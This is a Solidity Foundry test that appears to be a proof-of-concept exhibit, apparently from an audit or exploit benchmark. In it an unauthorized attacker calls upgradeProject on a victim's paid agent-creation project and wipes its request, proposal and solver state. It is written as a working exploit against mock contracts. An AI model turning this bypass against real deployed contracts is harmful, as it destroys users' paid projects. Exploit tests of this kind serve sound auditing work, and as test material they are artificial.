// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_284_L06_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xB0B);
        address attacker = vm.addr(0xBAD);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _configurePayment();

        bytes32 pid = keccak256("agent-creation-project");
        _victimCreatesAgent(victim, pid);

        (,, bytes32[] memory beforeIds) = blueprint.getProjectInfo(pid);
        assertEq(beforeIds.length, 1, "victim request not active");

        bool ok = _bypass(
            "anyoneUpgradeProject",
            address(blueprint),
            abi.encodeWithSignature("upgradeProject(bytes32)", pid)
        );
        assertTrue(ok, "bypass failed");

        (address solver, bytes32 proposalId, bytes32[] memory afterIds) = blueprint.getProjectInfo(pid);
        assertEq(afterIds.length, 0, "requestDeploymentID not reset");
        assertEq(proposalId, bytes32(0), "requestProposalID not reset");
        assertEq(solver, address(0), "proposedSolverAddr not reset");
    }

    function _configurePayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _victimCreatesAgent(address victim, bytes32 pid) private {
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);
        vm.prank(victim);
        blueprint.createAgentWithToken(
            pid,
            "base64Proposal",
            workerAddress,
            "serverURL",
            address(mockToken)
        );
    }
}
